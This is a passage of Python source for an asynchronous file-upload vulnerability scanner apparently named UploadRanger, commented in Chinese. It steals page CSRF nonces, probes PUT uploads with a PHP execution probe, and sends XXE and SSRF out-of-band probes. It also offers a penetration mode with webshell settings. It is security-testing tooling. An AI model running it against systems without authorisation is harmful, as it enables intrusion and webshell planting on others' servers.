#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
异步扫描器 - 整合upload_forge功能
"""

import asyncio
import json
import random
import re
import sys
import uuid
from urllib.parse import quote, urljoin, urlparse
from typing import List, Optional, Callable, Any
from datetime import datetime

from .async_http_client import AsyncHTTPClient
from .async_response_analyzer import AsyncResponseAnalyzer, ScanHttpResponse, wrap_raw_response
from .form_parser import FormParser
from .fingerprinter import (
    EnvironmentFingerprinter,
    EnvironmentProfile,
    filter_payloads_by_profile,
)
from .raw_http_client import RawHTTPClient
from .models import (
    ScanResult, VulnerabilityFinding, TrafficLog,
    RISK_CRITICAL, RISK_HIGH, RISK_MEDIUM, RISK_LOW,
    CONFIDENCE_CERTAIN, CONFIDENCE_HIGH, CONFIDENCE_MEDIUM
)
from .url_guard import safe_verification_url
from .request_template import RequestTemplate
from .request_mutator import mutate_file
from .request_builder import build_raw_request
from .param_injection import (
    collect_injectable_fields, build_param_injection_payloads, MAX_INJECTION_ITEMS,
)
from .http_methods import (
    parse_options_response, build_put_target, extract_put_location,
)
from .app_profiles import load_app_profiles, match_app_profile, evaluate_exempt
from .oob_verifier import OOBVerifier, create_verifier, PLATFORM_NONE


# =============================================================================
# M1: 并发池与速率档
# =============================================================================
# 三档并发（默认 conservative）。上限 20 与 MCP/GUI 约束一致；竞态攻击引擎
# 不在本版本范围（如启用须独立二次确认），此处并发仅用于扫描提速。
CONCURRENCY_TIERS = {"conservative": 5, "standard": 10, "aggressive": 20}
CONCURRENCY_MAX = 20
# 任务启动间隔（秒）。
# 【修复 P0 节奏失控】v1.4.0 初版保守档 0.15s/任务：1200 payload × 0.15s =
# 180s 纯启动等待（实测 level1 扫描 0.7s → 225.5s）。弱目标保护的实际价值
# 已由并发档位（Semaphore 上限）、单请求超时、连续失败熔断三道机制承担，
# 且 engine/Raw 均发送 Connection: close，不存在可被节奏保护的连接复用场景
# ——该间隔只剩纯等待副作用。v1.4.1 起默认全部归零（与 v1.3.0 行为对齐），
# 保留 _pace() 骨架以便未来需要时按"每秒新建连接数"语义重新实现。
PACE_INTERVALS = {"conservative": 0.0, "standard": 0.0, "aggressive": 0.0}


def normalize_concurrency(value) -> int:
    """并发参数归一化：接受档位名或整数，钳制到 [1, CONCURRENCY_MAX]。"""
    if isinstance(value, str):
        value = CONCURRENCY_TIERS.get(value.strip().lower(), CONCURRENCY_TIERS["conservative"])
    try:
        value = int(value)
    except (TypeError, ValueError):
        value = CONCURRENCY_TIERS["conservative"]
    return max(1, min(CONCURRENCY_MAX, value))


def _cap_bytes(data: bytes, limit: int = 1_048_576) -> bytes:
    """【修复 P2】结果 dict 的 bytes 字段统一 1MB 封顶（判定用实时对象不受影响）"""
    try:
        return data[:limit] if data and len(data) > limit else (data or b"")
    except Exception:
        return b""


class AsyncScanner:
    """异步文件上传漏洞扫描器"""
    
    def __init__(self):
        self.analyzer = AsyncResponseAnalyzer()
        self.results = []
        self.running = False
        self._on_log_callback = None
        self.max_payloads = 1200  # 默认Payload数量限制（与GUI一致）
        # 【新增】扫描状态保存，支持继续扫描
        self._last_progress = 0  # 上次扫描到的位置
        self._saved_payloads = []  # 保存的payload列表
        self._scan_config = {}  # 保存的扫描配置
        self._scan_nonce = ""
        # 由 strategy_mode 控制：自适应模式允许在“真实验证成功”后跳过同后缀余项；
        # 全量模式必须逐项请求，不能启用早停。
        self.enable_extension_early_stop = False
    
    async def scan(self, 
                   target_url: str, 
                   file_param: str = "file",
                   upload_dir: Optional[str] = None,
                   proxies: Optional[dict] = None,
                   headers: Optional[dict] = None,
                   cookies: Optional[str] = None,
                   on_log_callback: Optional[Callable[[str], None]] = None,
                   on_traffic_callback: Optional[Callable[[TrafficLog], None]] = None,
                   on_finding_callback: Optional[Callable[[VulnerabilityFinding], None]] = None,
                   on_result_callback: Optional[Callable[[dict], None]] = None,
                   on_traffic_update_callback: Optional[Callable[[int, bool], None]] = None,
                   max_payloads: int = 1200,
                   progress_callback: Optional[Callable[[str, int], None]] = None,
                   timeout: int = 30,
                   use_raw_multipart: bool = True,
                   use_fingerprint: bool = True,
                   selected_extensions: Optional[List[str]] = None,
                   extra_fields: Optional[dict] = None,
                   scan_mode: str = "security",  # 【新增】security / penetration
                   webshell_config: Optional[dict] = None,
                   request_template: Optional[RequestTemplate] = None,
                   custom_payloads: Optional[List[dict]] = None,
                   strategy_mode: str = "adaptive",
                   resume_from: int = 0,
                   smart_extensions: bool = True,  # 【新增】smart_extensions 智能后缀优选
                   resume_order_sig: str = "",  # 【新增】断点续扫的 payload 顺序签名（上轮 stop 时记录）
                   verify_ssl: bool = True,  # 【新增】TLS 证书校验开关（自签名靶场需显式关闭）
                   concurrency: int = 5,  # 【M1】并发档位（conservative/standard/aggressive 或整数，上限 20）
                   oob_config: Optional[dict] = None,  # 【M4】带外验证配置 {platform, token, api_key}
                   use_app_profiles: bool = True,  # 【M7】L5 应用画像（WordPress/Strapi/Nextcloud）
                   use_put_probe: bool = True,  # 【M3】OPTIONS/PUT 通道探测
                   log_id_base: int = 0,  # 【新增】流量日志 id 起始偏移（续扫续号，防跨轮撞号）
                   initial_finding_keys: Optional[List] = None) -> ScanResult:  # 【P2-1】上段已报漏洞键（(target, ext) 列表），续扫跨段去重
        """执行扫描"""
        self.running = True
        self._scan_nonce = uuid.uuid4().hex[:10]
        # 【M1】并发池与速率档初始化：并发上限 20；速率随并发档位联动
        self._concurrency = normalize_concurrency(concurrency)
        if self._concurrency <= CONCURRENCY_TIERS["conservative"]:
            self._pace_interval = PACE_INTERVALS["conservative"]
        elif self._concurrency <= CONCURRENCY_TIERS["standard"]:
            self._pace_interval = PACE_INTERVALS["standard"]
        else:
            self._pace_interval = PACE_INTERVALS["aggressive"]
        self._next_launch = 0.0
        self._consecutive_405 = 0  # 【P1-3】连续 405 熔断计数（每轮重置）
        self._aborted = False  # 【P1-3】熔断标志：在飞任务回调前据此丢弃结果
        # 【M4】OOB 验证器（未配置时为 None，验证段静默跳过并记一行日志）
        self._oob: Optional[OOBVerifier] = None
        self._oob_tokens: list = []
        oob_cfg = dict(oob_config or {})
        if str(oob_cfg.get("platform") or PLATFORM_NONE).lower() != PLATFORM_NONE:
            try:
                cand = create_verifier(
                    platform=str(oob_cfg.get("platform")),
                    token=str(oob_cfg.get("token") or ""),
                    api_key=str(oob_cfg.get("api_key") or ""),
                )
                if cand.is_configured:
                    self._oob = cand
                else:
                    if on_log_callback:
                        on_log_callback("[OOB] 平台已指定但 token 为空，带外验证不可用，本轮跳过")
            except Exception as oob_exc:
                if on_log_callback:
                    on_log_callback(f"[OOB] 初始化失败，本轮跳过带外验证: {oob_exc}")
        # 【M7】应用画像（预检后填充）
        self._app_profile = None
        # 【修复 P1】画像 CSRF 头（如 WP X-WP-Nonce）在预检段提取，而 Raw 客户端
        # 在预检段之后才创建——此前 set_header 落在 None 上全部丢失（WP 靶场
        # 118 个 POST 全 403）。先暂存，Raw 客户端创建完成后补注入。
        self._profile_pending_headers: dict = {}
        start_time = datetime.now()
        if max_payloads is None:
            max_payloads = self.max_payloads
        
        if on_log_callback:
            on_log_callback("=== AsyncScanner.scan() 开始 ===")
            on_log_callback(f"参数: target_url={target_url}, file_param={file_param}")
            on_log_callback(f"max_payloads={max_payloads}, use_fingerprint={use_fingerprint}")
            on_log_callback(f"running状态: {self.running}")
            on_log_callback(f"本轮验证标识: {self._scan_nonce}")
        
        # 解析cookies
        cookie_dict = {}
        if cookies:
            for cookie in cookies.split(';'):
                if '=' in cookie:
                    k, v = cookie.strip().split('=', 1)
                    cookie_dict[k] = v
        
        # 创建HTTP客户端
        engine = AsyncHTTPClient(proxies=proxies, headers=headers, cookies=cookie_dict, timeout=timeout, verify_ssl=verify_ssl)
        engine.set_log_callback(on_traffic_callback)
        # 【修复 P1】续扫续号：每轮新建 engine 会使 request_counter 从 1 重编，
        # 与 GUI 流量面板里上一轮的 log_id 撞号，颜色/跳转/详情联动全部命中旧行。
        # 续扫时由调用方传入上轮最大 id 作为起始偏移，保证 id 全程唯一。
        try:
            engine.request_counter = max(0, int(log_id_base))
        except Exception:
            engine.request_counter = 0
        
        scan_result = ScanResult(target=target_url, start_time=start_time)
        # 【M5】流量记录器：把本轮全部 TrafficLog 汇入 scan_result.traffic_history，
        # 供报告导出（流量摘要/状态分布）与 MCP uploadranger_result 使用。
        # v1.3.0 该字段从未被填充（仅 GUI traffic_viewer 收流），属潜在缺口。
        def _traffic_recorder(log: TrafficLog):
            try:
                scan_result.traffic_history.append(log)
            except Exception:
                pass
            if on_traffic_callback:
                on_traffic_callback(log)

        self._traffic_cb = _traffic_recorder
        self._traffic_update_cb = on_traffic_update_callback
        self._on_result_callback = on_result_callback
        self._on_finding_callback = on_finding_callback
        self._on_log_callback = on_log_callback
        self._request_template = request_template
        self._use_raw = False
        self._raw_client: Optional[RawHTTPClient] = None
        if on_log_callback and proxies:
            on_log_callback(f"已启用代理: {', '.join(f'{k}={v}' for k, v in proxies.items())}")
        
        upload_url = target_url
        extra_fields = dict(extra_fields or {})
        if request_template is not None:
            request_template.validate()
            target_url = request_template.url
            upload_url = request_template.url
            if request_template.file_parts:
                file_param = request_template.file_parts[0].field
            extra_fields.update(request_template.form_fields)

        profile = EnvironmentProfile()
        # 【修复 P1】模板模式 M7 画像：此前 request_template 非 None 时整个预检段
        # 被跳过，画像完全不生效。模板模式跳过表单发现/指纹推断是合理语义
        # （用户明确指定请求形态），但画像匹配（认证头注入、成功字段提示、
        # payload 策略偏好）与请求形态无关——独立补一段：补取首页做被动匹配。
        if use_app_profiles and use_fingerprint and request_template is not None:
            try:
                if on_log_callback:
                    on_log_callback("正在获取目标页面进行应用画像匹配（模板模式）...")
                _pre_t = await asyncio.wait_for(engine.get(target_url), timeout=30)
                _profiles_t = load_app_profiles()
                _prof_t, _conf_t, _evid_t = match_app_profile(_profiles_t, target_url, _pre_t)
                if _prof_t and _conf_t >= _prof_t.threshold:
                    self._app_profile = _prof_t
                    if on_log_callback:
                        on_log_callback(
                            f"[画像] 命中 L5 应用画像 {self._app_profile.to_summary()} "
                            f"(置信度 {_conf_t:.2f}) | 证据: {'; '.join(_evid_t[:3])}")
                    # CSRF 头注入（engine 立即生效；Raw 暂存后补注入）
                    if str(_prof_t.csrf.get("mode")) == "header" and _prof_t.csrf.get("name"):
                        _pat_t = str(_prof_t.csrf.get("extract_pattern") or "")
                        _m_t = re.search(_pat_t, _pre_t.text) if _pat_t else None
                        if _m_t:
                            _hn_t = str(_prof_t.csrf["name"])
                            _hv_t = next((g for g in _m_t.groups() if g), _m_t.group(1))
                            try:
                                engine.client.headers[_hn_t] = _hv_t
                            except Exception:
                                engine.headers[_hn_t] = _hv_t
                            self._profile_pending_headers[_hn_t] = _hv_t
                            if on_log_callback:
                                on_log_callback(f"[画像] 已注入 {_hn_t}（页面 nonce 提取）")
            except Exception as prof_t_exc:
                if on_log_callback:
                    on_log_callback(f"[画像] 模板模式画像匹配失败（跳过）: {prof_t_exc}")
        if use_fingerprint and request_template is None:
            try:
                if on_log_callback:
                    on_log_callback("正在获取目标页面进行环境指纹检测...")
                
                # 添加超时保护，避免指纹检测卡住
                pre = await asyncio.wait_for(engine.get(target_url), timeout=30)
                
                if on_log_callback:
                    on_log_callback("正在分析环境指纹...")
                    
                fp = EnvironmentFingerprinter()
                profile = fp.fingerprint(target_url, pre)
                
                if on_log_callback:
                    on_log_callback(fp.get_fingerprint_summary().replace("\n", " | "))

                if on_log_callback:
                    on_log_callback("正在解析页面表单...")
                    
                try:
                    parser = FormParser(None)
                    forms = parser.find_upload_forms(target_url, pre.text)
                    
                    if on_log_callback:
                        on_log_callback(f"发现 {len(forms)} 个上传表单")
                        
                except Exception as e:
                    if on_log_callback:
                        on_log_callback(f"表单解析失败: {e}")
                    forms = []

                picked = None
                if forms:
                    # 优先选择包含当前 file_param 的表单；其次选第一个上传表单
                    for f in forms:
                        for ff in (f.get("file_fields") or []):
                            if (ff.get("name") or "").strip() == (file_param or "").strip():
                                picked = f
                                break
                        if picked:
                            break
                    if not picked:
                        picked = forms[0]

                # 【新增】JS 渲染上传组件兜底：layui(upload.render)/fetch/axios 等
                # 把上传接口写在页面 <script> 里，经典 <form> 解析不到。无表单时
                # 用 collect_upload_hints 的 JS 推测候选补位（仅同源，过门禁）。
                if picked is None:
                    try:
                        hints = FormParser.collect_upload_hints(target_url, pre.text)
                        js_hints = [h for h in hints if h.get("kind") == "api"]
                        for h in js_hints:
                            hint_url = h.get("url") or ""
                            if hint_url and safe_verification_url(hint_url, target_url):
                                upload_url = hint_url
                                if h.get("file_field"):
                                    file_param = h["file_field"]
                                if on_log_callback:
                                    on_log_callback(
                                        f"已从页面 JS 推断上传接口: {upload_url}  file字段={file_param}"
                                        f"（来源: {h.get('source', 'js')}，JS 渲染上传组件需人工复核）"
                                    )
                                break
                    except Exception as e:
                        if on_log_callback:
                            on_log_callback(f"JS 上传接口推测失败: {e}")

                if picked:
                    discovered_upload_url = picked.get("action") or target_url
                    # 页面表单属于不可信远程输入。自动发现只能跟随与初始
                    # 目标严格同源的 action，避免恶意页面把扫描器导向内网或
                    # 其他站点；需要跨站上传时，用户可显式填写目标或导入 Raw 请求。
                    if safe_verification_url(discovered_upload_url, target_url):
                        upload_url = discovered_upload_url
                    else:
                        if on_log_callback:
                            on_log_callback(
                                f"[安全] 已忽略自动发现的跨域/私网上传地址: {discovered_upload_url}"
                            )
                        picked = None

                if picked:
                    ff_list = picked.get("file_fields") or []
                    if ff_list and not (file_param or "").strip():
                        file_param = (ff_list[0].get("name") or "file").strip() or "file"
                    elif ff_list and all((ff.get("name") or "").strip() != (file_param or "").strip() for ff in ff_list):
                        # 若页面只有一个 file 字段，自动修正 file_param
                        if len(ff_list) == 1:
                            file_param = (ff_list[0].get("name") or "file").strip() or "file"
                    # 页面自动推断字段作为默认值，调用方显式传入的字段优先，
                    # 避免真实抓包/自定义模板中的 CSRF、action 等被覆盖。
                    inferred_fields = dict(picked.get("other_fields") or {})
                    inferred_fields.update(extra_fields)
                    extra_fields = inferred_fields
                    # 自动提取并注入 CSRF token（避免对有 CSRF 保护的目标全部 403）
                    try:
                        fp_parser = FormParser(None)
                        csrf_tokens = fp_parser.extract_csrf_token(pre.text)
                        if csrf_tokens:
                            extra_fields.update(csrf_tokens)
                            if on_log_callback:
                                on_log_callback(f"检测到 CSRF Token，已自动注入: {', '.join(csrf_tokens.keys())}")
                    except Exception:
                        pass
                    if on_log_callback and upload_url != target_url:
                        on_log_callback(f"已从页面表单推断上传接口: {upload_url}  file字段={file_param}")
                    if on_log_callback and extra_fields:
                        on_log_callback(f"表单附带字段: {', '.join(list(extra_fields.keys())[:8])}")

                # 【M7】L5 应用画像匹配（被动证据，不发探测请求）。
                # 显式用户配置优先：file_param 非默认值时不覆盖字段名；
                # 表单/JS 已发现端点时不覆盖上传地址。
                if use_app_profiles:
                    try:
                        _profiles = load_app_profiles()
                        _prof, _conf, _evid = match_app_profile(_profiles, target_url, pre)
                        if _prof and _conf >= _prof.threshold:
                            self._app_profile = _prof
                            if on_log_callback:
                                on_log_callback(
                                    f"[画像] 命中 L5 应用画像 {self._app_profile.to_summary()} "
                                    f"(置信度 {_conf:.2f}) | 证据: {'; '.join(_evid[:3])}"
                                )
                            # 端点兜底：仅在表单与 JS 推断都没找到上传地址时
                            if picked is None and _prof.endpoints and upload_url == target_url:
                                for _ep in _prof.endpoints:
                                    _ep_url = urljoin(target_url, _ep["path"])
                                    if safe_verification_url(_ep_url, target_url):
                                        upload_url = _ep_url
                                        if _ep.get("file_field"):
                                            file_param = _ep["file_field"]
                                        if on_log_callback:
                                            on_log_callback(
                                                f"[画像] 应用画像端点: {_ep['method']} {_ep['path']} "
                                                f"file字段={file_param or 'raw-body'}"
                                            )
                                        break
                            # file 字段名：仅当调用方仍为默认 "file" 时按画像覆盖
                            if picked is None and _prof.file_field and (file_param or "").strip() == "file":
                                file_param = _prof.file_field
                            # CSRF 头注入（如 WordPress X-WP-Nonce：从页面 JSON 中提取）
                            if str(_prof.csrf.get("mode")) == "header" and _prof.csrf.get("name"):
                                _pat = str(_prof.csrf.get("extract_pattern") or "")
                                _m = re.search(_pat, pre.text) if _pat else None
                                if _m:
                                    _hdr_name = str(_prof.csrf["name"])
                                    # 多分组交替 pattern（如 WP 双形态 nonce）：取第一个非空组
                                    _hdr_value = next((g for g in _m.groups() if g), _m.group(1))
                                    try:
                                        engine.client.headers[_hdr_name] = _hdr_value
                                    except Exception:
                                        engine.headers[_hdr_name] = _hdr_value
                                    # Raw 客户端此刻尚未创建（预检段先于 Raw 创建），
                                    # 暂存后在 Raw 创建完成后补注入
                                    self._profile_pending_headers[_hdr_name] = _hdr_value
                                    if on_log_callback:
                                        on_log_callback(f"[画像] 已注入 {_hdr_name}（页面 nonce 提取）")
                    except Exception as prof_exc:
                        if on_log_callback:
                            on_log_callback(f"[画像] 应用画像匹配失败（跳过）: {prof_exc}")
            except Exception as ex:
                if on_log_callback:
                    on_log_callback(f"环境指纹预检失败（使用默认策略）: {ex}")
        
        if use_raw_multipart and request_template is None:
            proxy_str = None
            if proxies:
                proxy_str = proxies.get("http://") or proxies.get("https://")
            try:
                self._raw_client = RawHTTPClient(timeout=timeout, proxy=proxy_str, verify_ssl=verify_ssl)
                self._raw_client.set_cookie(cookie_dict)
                if headers:
                    for hk, hv in headers.items():
                        self._raw_client.set_header(hk, hv)
                self._raw_client.set_header("Referer", target_url)
                self._use_raw = True
                # 【修复 P1】补注入画像 CSRF 头（预检段提取时 Raw 客户端尚不存在）
                for _ph, _pv in self._profile_pending_headers.items():
                    self._raw_client.set_header(_ph, _pv)
                if self._profile_pending_headers and on_log_callback:
                    on_log_callback(
                        f"[画像] Raw 客户端补注入认证头: {', '.join(self._profile_pending_headers.keys())}")
                # 【实测修复】php -S 等单线程服务器：httpx 连接池的空闲 keep-alive
                # 连接会占死唯一处理槽，Raw socket 上传"接收 headers 超时(0 bytes)"。
                # Raw 上传与 httpx 验证 GET 混用时，engine 逐请求 Connection: close，
                # 消除空闲连接饿死问题（代价：同机靶场 QPS 略降，正确性优先）。
                engine.client.headers["Connection"] = "close"
            except Exception as ex:
                if on_log_callback:
                    on_log_callback(f"Raw 客户端初始化失败，回退 httpx 上传: {ex}")
                self._raw_client = None
                self._use_raw = False
        
        if on_log_callback:
            on_log_callback("正在生成payloads...")
        builtin_payloads = self._generate_payloads(None, selected_extensions, scan_mode, webshell_config)
        custom_payloads = self._normalize_custom_payloads(custom_payloads, selected_extensions)

        # 【M4】OOB 探针 payload：SVG XXE / DOCX XXE / SVG 远程引用（SSRF 类），
        # 全部为无害内容（只回连 OOB 域，不读本地文件不执行命令）。
        oob_payloads: List[dict] = []
        if self._oob is not None and self._oob.is_configured:
            for tag in ("svgxee", "docxxee", "svgfetch"):
                tok = self._oob.generate_token(prefix=f"ur{tag}")
                self._oob_tokens.append((tag, tok))
            tok_svgxee = next(t for tg, t in self._oob_tokens if tg == "svgxee")
            tok_docx = next(t for tg, t in self._oob_tokens if tg == "docxxee")
            tok_fetch = next(t for tg, t in self._oob_tokens if tg == "svgfetch")
            oob_payloads = [
                {
                    "type": "oob_svg_xee", "ext": "svg",
                    "filename": f"probe_{tok_svgxee}.svg",
                    "content": self._oob.wrap_svg_xee(tok_svgxee),
                    "desc": "OOB 探针: SVG XXE 实体回连（安全模式无害）",
                    "source": "custom", "strategy": "oob_probe", "priority": 85,
                },
                {
                    "type": "oob_docx_xee", "ext": "docx",
                    "filename": f"probe_{tok_docx}.docx",
                    "content": self._oob.wrap_docx_xee(tok_docx),
                    "desc": "OOB 探针: DOCX 外部实体回连（安全模式无害）",
                    "source": "custom", "strategy": "oob_probe", "priority": 85,
                },
                {
                    "type": "oob_svg_fetch", "ext": "svg",
                    "filename": f"probe_{tok_fetch}.svg",
                    "content": self._oob.wrap_svg_remote_image(tok_fetch),
                    "desc": "OOB 探针: SVG 远程引用回连（盲 SSRF 类，安全模式无害）",
                    "source": "custom", "strategy": "oob_probe", "priority": 85,
                },
            ]
            if on_log_callback:
                on_log_callback(f"[OOB] 已注册 {len(self._oob_tokens)} 个带外探针 token（扫描结束后轮询）")
        elif on_log_callback:
            on_log_callback("[OOB] 未配置带外验证平台（interactsh/ceye），本轮跳过带外验证")

        # 【M2】参数级注入 payload：仅在目标确实存在可注入字段时生成。
        # 【修复 P1】模板模式不再停跑：字段来源改为模板表单字段。
        inject_payloads: List[dict] = []
        _m2_field_src = {}
        if request_template is not None:
            _m2_field_src = {
                k: v for k, v in dict(request_template.form_fields or {}).items()
                if not any(s in str(k).lower() for s in ("csrf", "token", "nonce", "wp"))
            }
        else:
            _m2_field_src = {
                k: v for k, v in dict(extra_fields or {}).items()
                if not any(s in str(k).lower() for s in ("csrf", "token", "nonce", "wp"))
            }
        if _m2_field_src:
            try:
                _injectable = collect_injectable_fields(
                    form_fields=_m2_field_src,
                    url_query=urlparse(upload_url).query if urlparse(upload_url).query else "",
                    explicit_fields=None,
                    reserved=[file_param],
                )
                if _injectable:
                    inject_payloads = build_param_injection_payloads(
                        _injectable, self._scan_nonce, MAX_INJECTION_ITEMS)
                    if on_log_callback:
                        on_log_callback(
                            f"[M2] 检测到 {len(_injectable)} 个可注入附加字段"
                            f"（{', '.join(f['name'] for f in _injectable[:5])}），"
                            f"生成 {len(inject_payloads)} 个参数注入探针"
                        )
            except Exception as inj_exc:
                if on_log_callback:
                    on_log_callback(f"[M2] 参数注入字段收集失败（跳过）: {inj_exc}")

        # 【M3】OPTIONS/PUT 通道探测：探测确认支持后才追加 PUT 上传 payload。
        # 【修复 P1】模板模式同样执行（PUT 探测与请求形态无关；PUT payload 在
        # _test_payload 中优先于模板分支，目标路径独立构造，不受模板影响）。
        from config import VERSION as _VERSION
        put_payloads: List[dict] = []
        self._put_probe_info: Optional[dict] = None
        if use_put_probe:
            try:
                opts_resp = await asyncio.wait_for(engine.request("OPTIONS", target_url), timeout=10)
                self._put_probe_info = parse_options_response(
                    opts_resp.status_code,
                    {k: v for k, v in opts_resp.headers.items()},
                )
                if self._put_probe_info.get("put_supported"):
                    safe_content = (
                        f"<!-- UploadRanger v{_VERSION} PUT probe nonce=UploadRanger_{self._scan_nonce} -->"
                    ).encode()
                    put_payloads = [
                        {
                            "type": "put_upload_txt", "ext": "txt", "method": "PUT",
                            "filename": f"ur_{self._scan_nonce}.txt",
                            "content": safe_content,
                            "desc": "raw-body PUT 上传通道（OPTIONS 探测确认支持）",
                            "source": "custom", "strategy": "put_upload", "priority": 80,
                        },
                        {
                            "type": "put_upload_php", "ext": "php", "method": "PUT",
                            "filename": f"ur_{self._scan_nonce}.php",
                            "content": self._generate_exec_probe("PHP", self._scan_nonce),
                            "desc": "raw-body PUT 脚本探针（仅回显随机标识，安全模式无害）",
                            "source": "custom", "strategy": "put_upload", "priority": 80,
                        },
                    ]
                    if on_log_callback:
                        on_log_callback(
                            f"[M3] OPTIONS 探测: Allow={self._put_probe_info.get('allow') or '未声明'}"
                            f" PUT={'支持' if self._put_probe_info.get('put_supported') else '不支持'}"
                            f" WebDAV={'是' if self._put_probe_info.get('dav') else '否'}"
                            f"，追加 {len(put_payloads)} 个 PUT 探针"
                        )
                elif on_log_callback:
                    on_log_callback(
                        f"[M3] OPTIONS 探测: PUT 通道未启用"
                        f"（Allow={self._put_probe_info.get('allow') or '未声明'}）"
                    )
            except Exception as put_exc:
                if on_log_callback:
                    on_log_callback(f"[M3] OPTIONS 探测失败（跳过 PUT 通道）: {put_exc}")

        # 【M6】二次渲染探针：先上传干净图片回读对比，再按差异构造稳定区变体
        render_probe_payloads: List[dict] = []
        # 【修复 P1】模板模式同样生成（上传经 _upload_with_fallback 走模板）；
        # 始终生成（与所选后缀无关的探测型 payload，成本低且判定价值高）
        if True:
            try:
                import io as _io2
                from PIL import Image as _PILImage2
                _bufA = _io2.BytesIO()
                _PILImage2.new("RGB", (16, 16),
                               (random.randint(60, 200), random.randint(60, 200), random.randint(60, 200))
                               ).save(_bufA, "PNG")
                _bufB = _io2.BytesIO()
                _PILImage2.new("RGB", (16, 16),
                               (random.randint(60, 200), random.randint(60, 200), random.randint(60, 200))
                               ).save(_bufB, "GIF")
                render_probe_payloads = [
                    {
                        "type": "render_probe_png", "ext": "png",
                        "filename": f"renderprobe_{self._scan_nonce}.png",
                        "content": _bufA.getvalue(),
                        "desc": "M6 二次渲染探针(PNG): 上传-回读-对比-构造",
                        "source": "custom", "strategy": "render_probe", "priority": 86,
                        "render_fmt": "png",
                    },
                    {
                        "type": "render_probe_gif", "ext": "gif",
                        "filename": f"renderprobe_{self._scan_nonce}.gif",
                        "content": _bufB.getvalue(),
                        "desc": "M6 二次渲染探针(GIF): 上传-回读-对比-构造",
                        "source": "custom", "strategy": "render_probe", "priority": 86,
                        "render_fmt": "gif",
                    },
                ]
            except Exception:
                render_probe_payloads = []

        if on_log_callback:
            on_log_callback(
                f"v1.4.0 编排: 参数注入={len(inject_payloads)} PUT={len(put_payloads)} "
                f"OOB={len(oob_payloads)} 渲染探针={len(render_probe_payloads)}"
            )

        if strategy_mode not in {"adaptive", "full", "manual"}:
            strategy_mode = "adaptive"
        self.enable_extension_early_stop = strategy_mode == "adaptive"

        # v1.4.0 编排顺序：自定义 > OOB/参数注入/PUT/渲染探针 > 内置词库，
        # 保证 payload 上限较小时探测型条目先于双扩展名矩阵进入队列。
        if strategy_mode == "manual":
            raw_list = self._merge_payloads(
                custom_payloads, oob_payloads, inject_payloads,
                put_payloads, render_probe_payloads)
        else:
            raw_list = self._merge_payloads(
                custom_payloads, oob_payloads, inject_payloads,
                put_payloads, render_probe_payloads, builtin_payloads)
        # 【修复 P2-8】探测型 payload（渲染/OOB/PUT 探针）此前固定 png/gif/php
        # 后缀，不受所选后缀约束（只选 txt 仍出现 .png/.gif 结果行）。这里把
        # 探测型条目的 ext/上传名统一归一到所选后缀集合（内容与判定逻辑不变）。
        _sel_exts = [str(e).lstrip('.').lower() for e in (selected_extensions or []) if str(e).strip()]
        if _sel_exts:
            _primary = _sel_exts[0]
            for _p in raw_list:
                _ptype = str(_p.get("type", ""))
                if not _ptype.startswith(("render_probe", "oob", "put")):
                    continue
                _pext = str(_p.get("ext", "")).lstrip('.').lower()
                if _pext and _pext in _sel_exts:
                    continue
                _old_name = str(_p.get("filename") or "")
                _stem = _old_name.rsplit('.', 1)[0] if '.' in _old_name else _old_name
                _p["ext"] = _primary
                if _old_name:
                    _p["filename"] = f"{_stem}.{_primary}"

        if on_log_callback:
            on_log_callback(
                f"Payload 编排: 模式={strategy_mode}，内置={len(builtin_payloads)}，"
                f"自定义={len(custom_payloads)}，去重后={len(raw_list)}"
            )
        # 【M6】结构注入型 polyglot 的 GD 模拟抗性自检（失败必须可见）。
        # 实测背景：PHP GD 全量重编码（见 payloads/polyglot_builder.py 文档），
        # 自检通过仅代表"保留元数据的管线"下存活。
        for _chk in getattr(self, "_m6_selfcheck", []) or []:
            if _chk.get("passed"):
                if on_log_callback:
                    on_log_callback(f"[M6自检] {_chk['payload']}: 特征存活 — {_chk['detail']}")
            else:
                if on_log_callback:
                    on_log_callback(
                        f"[M6自检未通过] {_chk['payload']}: {_chk['detail']}"
                        f" → 该 payload 仅对未启用二次渲染的目标有意义（如 getimagesize 型校验）"
                    )
        
        if strategy_mode == "adaptive" and use_fingerprint:
            if on_log_callback:
                on_log_callback(
                    "智能策略: 按环境指纹排序并排除不适用的内置变体；"
                    "自定义 Payload 始终保留"
                )
            builtin_only = [p for p in raw_list if p.get("source") != "custom"]
            selected_builtin = filter_payloads_by_profile(
                builtin_only, profile, max_payloads, apply_disable=True, prioritize=True
            )
            # 【M7】payload_profile：forbid 剔除无效策略 + prefer 前置（仅作用
            # 于内置词库；用户自定义 payload 永远保留，显式配置优先）。
            if self._app_profile and selected_builtin:
                from .fingerprinter import infer_payload_strategies as _infer_tags
                _forbid = {t.lower() for t in self._app_profile.payload_forbid}
                _prefer = [t.lower() for t in self._app_profile.payload_prefer]
                if _forbid:
                    _kept, _dropped = [], []
                    for _p in selected_builtin:
                        try:
                            _tags = {t.lower() for t in _infer_tags(_p)}
                        except Exception:
                            _tags = set()
                        (_dropped if _tags & _forbid else _kept).append(_p)
                    selected_builtin = _kept
                    if on_log_callback and _dropped:
                        on_log_callback(
                            f"[画像:{self._app_profile.id}] forbid 剔除 {len(_dropped)} 个无效策略 payload"
                        )
                if _prefer:
                    _pref_rank = {t: i for i, t in enumerate(_prefer)}
                    def _prefer_key(_p):
                        try:
                            _tags = {t.lower() for t in _infer_tags(_p)}
                        except Exception:
                            return 500
                        return min((_pref_rank[t] for t in _tags if t in _pref_rank), default=500)
                    selected_builtin = sorted(selected_builtin, key=_prefer_key)
                    if on_log_callback:
                        on_log_callback(
                            f"[画像] prefer 前置: {', '.join(_prefer[:4])}"
                        )
            # v1.4.0：source=custom 的探测组（OOB/注入/PUT/渲染探针/真自定义）
            # 原样保留，不经指纹过滤丢弃。
            custom_like = [p for p in raw_list if p.get("source") == "custom"]
            payloads = self._merge_payloads(custom_like, selected_builtin)[:max_payloads]
            if on_log_callback:
                on_log_callback(
                    f"智能策略结果: {len(payloads)} 个；环境={profile.server}/"
                    f"{profile.os}/{profile.language}，置信度={profile.fingerprint_confidence:.2f}"
                )
        else:
            payloads = raw_list[:max_payloads]
            if on_log_callback:
                on_log_callback(f"{strategy_mode} 模式不裁剪策略，实际请求: {len(payloads)} 个")

        # 【新增】智能后缀优选：指纹检测已完成（profile 已生成）、payload 已编排完毕，
        # 在进入主循环前按检测到的后端语言把语言相关扩展名的 payload 前置。
        # 只重排不删除任何 payload；指纹关闭或未识别时保持原顺序。
        if smart_extensions and payloads:
            lang_ext_map = {
